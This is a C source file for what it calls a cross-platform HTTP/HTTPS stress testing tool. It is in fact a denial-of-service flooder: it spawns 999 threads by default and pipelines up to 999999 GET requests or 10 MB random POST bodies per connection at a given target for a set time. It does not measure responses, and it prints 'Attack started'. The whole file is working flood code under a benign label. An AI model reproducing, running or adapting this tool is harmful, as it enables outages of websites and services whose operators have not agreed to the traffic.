/**
 * Cross-Platform HTTP/HTTPS Stress Testing Tool
 * Supports both Windows and Linux platforms
 */

/* Platform-specific includes */
#ifdef _WIN32
    /* Windows includes */
    #define WIN32_LEAN_AND_MEAN
    #include <windows.h>
    #include <winsock2.h>
    #include <ws2tcpip.h>
    #pragma comment(lib, "ws2_32.lib")
    /* OpenSSL libraries for Windows */
    #pragma comment(lib, "libssl.lib")
    #pragma comment(lib, "libcrypto.lib")
#else
    /* Linux includes */
    #include <unistd.h>
    #include <sys/socket.h>
    #include <netinet/in.h>
    #include <arpa/inet.h>
    #include <pthread.h>
#endif

/* Common includes */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <time.h>
#include <stdbool.h>

/* OpenSSL includes */
#include <openssl/ssl.h>
#include <openssl/err.h>

/* Platform-independent atomic operations */
#ifdef _WIN32
    #include <windows.h>
    typedef LONG volatile atomic_bool;
    #define atomic_load(ptr) (*(ptr))
    #define atomic_store(ptr, val) (*(ptr) = (val))
#else
    #include <stdatomic.h>
    typedef atomic_bool atomic_bool;
#endif

/* Platform-independent threading */
#ifdef _WIN32
    typedef HANDLE thread_t;
    typedef DWORD thread_func_return_t;
    typedef thread_func_return_t (WINAPI *thread_func_t)(LPVOID);
    #define THREAD_FUNC_DEFINE(name, arg) thread_func_return_t WINAPI name(LPVOID arg)
    
    void thread_create(thread_t *thread, thread_func_t start_routine, void *arg) {
        *thread = CreateThread(NULL, 0, start_routine, arg, 0, NULL);
    }
    
    void thread_join(thread_t thread) {
        WaitForSingleObject(thread, INFINITE);
        CloseHandle(thread);
    }
    
    void thread_cancel(thread_t thread) {
        TerminateThread(thread, 0);
    }
#else
    typedef pthread_t thread_t;
    typedef void* thread_func_return_t;
    typedef thread_func_return_t (*thread_func_t)(void*);
    #define THREAD_FUNC_DEFINE(name, arg) thread_func_return_t name(void *arg)
    
    void thread_create(thread_t *thread, thread_func_t start_routine, void *arg) {
        pthread_create(thread, NULL, start_routine, arg);
    }
    
    void thread_join(thread_t thread) {
        pthread_join(thread, NULL);
    }
    
    void thread_cancel(thread_t thread) {
        pthread_cancel(thread);
    }
#endif

/* Platform-independent socket handling */
#ifdef _WIN32
    typedef SOCKET socket_t;
    #define SOCKET_ERROR_VALUE INVALID_SOCKET
    
    int socket_close(socket_t sock) {
        return closesocket(sock);
    }
    
    void socket_init() {
        WSADATA wsaData;
        WSAStartup(MAKEWORD(2, 2), &wsaData);
    }
    
    void socket_cleanup() {
        WSACleanup();
    }
#else
    typedef int socket_t;
    #define SOCKET_ERROR_VALUE -1
    
    int socket_close(socket_t sock) {
        return close(sock);
    }
    
    void socket_init() {
        /* Nothing to do in Linux */
    }
    
    void socket_cleanup() {
        /* Nothing to do in Linux */
    }
#endif

/* Platform-independent sleep function (milliseconds) */
void sleep_ms(int milliseconds) {
    #ifdef _WIN32
        Sleep(milliseconds);
    #else
        struct timespec ts;
        ts.tv_sec = milliseconds / 1000;
        ts.tv_nsec = (milliseconds % 1000) * 1000000;
        nanosleep(&ts, NULL);
    #endif
}

/* Default values */
#define DEFAULT_WORKERS 999
#define DEFAULT_RPC 999999

/* Structure to hold URL components */
typedef struct {
    char *host;
    int port;
    char *path;
    bool is_https;
} URL;

/* Structure for worker arguments */
typedef struct {
    URL *url;
    int rpc;
    char *payload;
    size_t payload_len;
} WorkerArgs;

/* Global atomic variable */
atomic_bool running = 1;

/* Initialize OpenSSL */
void init_openssl() {
    #if OPENSSL_VERSION_NUMBER < 0x10100000L
        SSL_library_init();
        OpenSSL_add_ssl_algorithms();
        SSL_load_error_strings();
    #else
        OPENSSL_init_ssl(OPENSSL_INIT_LOAD_SSL_STRINGS | OPENSSL_INIT_LOAD_CRYPTO_STRINGS, NULL);
    #endif
}

/* Cleanup OpenSSL */
void cleanup_openssl() {
    #if OPENSSL_VERSION_NUMBER < 0x10100000L
        EVP_cleanup();
    #endif
    /* Newer OpenSSL versions handle cleanup automatically */
}

/* Parse URL to extract host, port, and path */
URL* parse_url(char *url_str) {
    URL *url = malloc(sizeof(URL));
    if (!url) return NULL;
    
    url->is_https = false; /* Default to HTTP */
    
    char *http = strstr(url_str, "http://");
    char *https = strstr(url_str, "https://");
    char *host_start;
    
    if (https) {
        host_start = https + 8; /* Skip "https://" */
        url->is_https = true;
    } else if (http) {
        host_start = http + 7; /* Skip "http://" */
    } else {
        free(url);
        return NULL;
    }

    char *path_start = strchr(host_start, '/');
    if (!path_start) path_start = host_start + strlen(host_start);

    char *port_start = strchr(host_start, ':');
    if (port_start && port_start < path_start) {
        size_t host_len = port_start - host_start;
        url->host = malloc(host_len + 1);
        if (!url->host) {
            free(url);
            return NULL;
        }
        strncpy(url->host, host_start, host_len);
        url->host[host_len] = '\0';
        url->port = atoi(port_start + 1);
    } else {
        size_t host_len = path_start - host_start;
        url->host = malloc(host_len + 1);
        if (!url->host) {
            free(url);
            return NULL;
        }
        strncpy(url->host, host_start, host_len);
        url->host[host_len] = '\0';
        url->port = url->is_https ? 443 : 80; /* Default port based on protocol */
    }

    if (path_start[0]) {
        size_t path_len = strlen(path_start);
        url->path = malloc(path_len + 1);
        if (!url->path) {
            free(url->host);
            free(url);
            return NULL;
        }
        strcpy(url->path, path_start);
    } else {
        url->path = malloc(2);
        if (!url->path) {
            free(url->host);
            free(url);
            return NULL;
        }
        strcpy(url->path, "/");
    }

    return url;
}

/* Generate a random payload of specified size */
char* generate_random_payload(size_t size) {
    char *payload = malloc(size);
    if (!payload) return NULL;
    const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    size_t charset_len = sizeof(charset) - 1;
    for (size_t i = 0; i < size; i++) {
        payload[i] = charset[rand() % charset_len];
    }
    return payload;
}

/* Build HTTP payload based on method */
char* build_payload(URL *url, const char *method, const char *body, size_t body_len, size_t *payload_len) {
    char host_header[256];
    snprintf(host_header, sizeof(host_header), "%s:%d", url->host, url->port);

    if (strcmp(method, "GET") == 0) {
        char *template = "GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n";
        int len = snprintf(NULL, 0, template, url->path, host_header);
        char *payload = malloc(len + 1);
        if (payload) {
            snprintf(payload, len + 1, template, url->path, host_header);
            *payload_len = len;
        }
        return payload;
    } else if (strcmp(method, "POST") == 0) {
        char *template = "POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: %zu\r\n\r\n";
        int header_len = snprintf(NULL, 0, template, url->path, host_header, body_len);
        char *payload = malloc(header_len + body_len + 1);
        if (payload) {
            snprintf(payload, header_len + 1, template, url->path, host_header, body_len);
            if (body && body_len > 0) {
                memcpy(payload + header_len, body, body_len);
            }
            *payload_len = header_len + body_len;
        }
        return payload;
    }
    return NULL;
}

/* Worker thread function - handles both HTTP and HTTPS */
THREAD_FUNC_DEFINE(worker, arg_ptr) {
    WorkerArgs *args = (WorkerArgs *)arg_ptr;
    URL *url = args->url;
    int rpc = args->rpc;
    char *payload = args->payload;
    size_t payload_len = args->payload_len;
    
    /* Setup SSL context if HTTPS is used */
    SSL_CTX *ssl_ctx = NULL;
    if (url->is_https) {
        #if OPENSSL_VERSION_NUMBER < 0x10100000L
            ssl_ctx = SSL_CTX_new(SSLv23_client_method());
        #else
            ssl_ctx = SSL_CTX_new(TLS_client_method());
        #endif
        
        if (!ssl_ctx) return 0;
        
        /* Set secure options - disable older protocols */
        SSL_CTX_set_options(ssl_ctx, SSL_OP_NO_SSLv2 | SSL_OP_NO_SSLv3);
    }

    while (atomic_load(&running)) {
        socket_t sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock == SOCKET_ERROR_VALUE) continue;

        struct sockaddr_in serv_addr = {0};
        serv_addr.sin_family = AF_INET;
        serv_addr.sin_port = htons(url->port);
        if (inet_pton(AF_INET, url->host, &serv_addr.sin_addr) <= 0) {
            socket_close(sock);
            continue;
        }

        if (connect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) < 0) {
            socket_close(sock);
            continue;
        }
        
        /* Setup SSL if HTTPS */
        SSL *ssl = NULL;
        if (url->is_https) {
            ssl = SSL_new(ssl_ctx);
            if (!ssl) {
                socket_close(sock);
                continue;
            }
            
            SSL_set_fd(ssl, (int)sock);
            if (SSL_connect(ssl) != 1) {
                SSL_free(ssl);
                socket_close(sock);
                continue;
            }
        }

        for (int i = 0; i < rpc && atomic_load(&running); i++) {
            size_t total = 0;
            while (total < payload_len) {
                int sent;
                if (url->is_https) {
                    sent = SSL_write(ssl, payload + total, (int)(payload_len - total));
                } else {
                    sent = send(sock, payload + total, (int)(payload_len - total), 0);
                }
                
                if (sent <= 0) break;
                total += sent;
            }
            if (total != payload_len) break;
        }
        
        /* Clean up SSL if used */
        if (url->is_https && ssl) {
            SSL_shutdown(ssl);
            SSL_free(ssl);
        }
        socket_close(sock);
    }
    
    /* Free SSL context if created */
    if (url->is_https && ssl_ctx) {
        SSL_CTX_free(ssl_ctx);
    }
    
    #ifdef _WIN32
        return 0;
    #else
        return NULL;
    #endif
}

int main(int argc, char *argv[]) {
    /* Seed random number generator */
    srand((unsigned int)time(NULL));
    
    /* Initialize socket API */
    socket_init();
    
    /* Initialize OpenSSL */
    init_openssl();

    /* Check for minimum required arguments */
    if (argc < 3) {
        printf("Usage: %s <target> [workers=%d] [rpc=%d] <timer> <method>\n", 
               argv[0], DEFAULT_WORKERS, DEFAULT_RPC);
        cleanup_openssl();
        socket_cleanup();
        return 1;
    }

    char *target = argv[1];
    int workers, rpc, timer;
    char *method;
    
    /* Handle optional arguments with defaults */
    if (argc == 6) {
        /* All arguments provided */
        workers = atoi(argv[2]);
        rpc = atoi(argv[3]);
        timer = atoi(argv[4]);
        method = argv[5];
    } else if (argc == 5) {
        /* Using default workers */
        workers = DEFAULT_WORKERS;
        rpc = atoi(argv[2]);
        timer = atoi(argv[3]);
        method = argv[4];
    } else if (argc == 4) {
        /* Using default workers and rpc */
        workers = DEFAULT_WORKERS;
        rpc = DEFAULT_RPC;
        timer = atoi(argv[2]);
        method = argv[3];
    } else if (argc == 3) {
        /* Only target and method provided */
        printf("Error: Timer and method are required\n");
        printf("Usage: %s <target> [workers=%d] [rpc=%d] <timer> <method>\n", 
               argv[0], DEFAULT_WORKERS, DEFAULT_RPC);
        cleanup_openssl();
        socket_cleanup();
        return 1;
    }

    /* Validate arguments */
    if (workers <= 0 || rpc <= 0 || timer <= 0 || (strcmp(method, "GET") != 0 && strcmp(method, "POST") != 0)) {
        printf("Invalid arguments\n");
        printf("  - workers must be positive (default: %d)\n", DEFAULT_WORKERS);
        printf("  - rpc must be positive (default: %d)\n", DEFAULT_RPC);
        printf("  - timer must be positive\n");
        printf("  - method must be GET or POST\n");
        cleanup_openssl();
        socket_cleanup();
        return 1;
    }

    URL *url = parse_url(target);
    if (!url) {
        printf("Invalid URL\n");
        cleanup_openssl();
        socket_cleanup();
        return 1;
    }

    char *random_body = NULL;
    size_t random_body_len = 0;
    if (strcmp(method, "POST") == 0) {
        random_body_len = 10485760; /* 10 MB */
        random_body = generate_random_payload(random_body_len);
        if (!random_body) {
            printf("Failed to allocate payload\n");
            free(url->host);
            free(url->path);
            free(url);
            cleanup_openssl();
            socket_cleanup();
            return 1;
        }
    }

    size_t payload_len;
    char *payload = build_payload(url, method, random_body, random_body_len, &payload_len);
    if (!payload) {
        printf("Failed to build payload\n");
        if (random_body) free(random_body);
        free(url->host);
        free(url->path);
        free(url);
        cleanup_openssl();
        socket_cleanup();
        return 1;
    }
    if (random_body) free(random_body);

    WorkerArgs worker_args = {url, rpc, payload, payload_len};
    thread_t *threads = malloc(workers * sizeof(thread_t));
    if (!threads) {
        free(payload);
        free(url->host);
        free(url->path);
        free(url);
        cleanup_openssl();
        socket_cleanup();
        return 1;
    }

    int created = 0;
    for (int i = 0; i < workers; i++) {
        thread_create(&threads[i], worker, &worker_args);
        created++;
    }

    printf("Attack started to %s using %s (%s)\n", target, method, url->is_https ? "HTTPS" : "HTTP");
    for (int t = timer; t > 0; t--) {
        printf("\rTime Remaining: %ds    ", t - 1);
        fflush(stdout);
        sleep_ms(1000);
    }
    printf("\n");

    /* Stop workers */
    atomic_store(&running, 0);
    sleep_ms(1000);

    /* Wait for threads to finish */
    for (int i = 0; i < created; i++) {
        thread_cancel(threads[i]);
        thread_join(threads[i]);
    }

    /* Cleanup */
    free(threads);
    free(payload);
    free(url->host);
    free(url->path);
    free(url);
    
    /* Clean up OpenSSL and socket API */
    cleanup_openssl();
    socket_cleanup();
    
    return 0;
}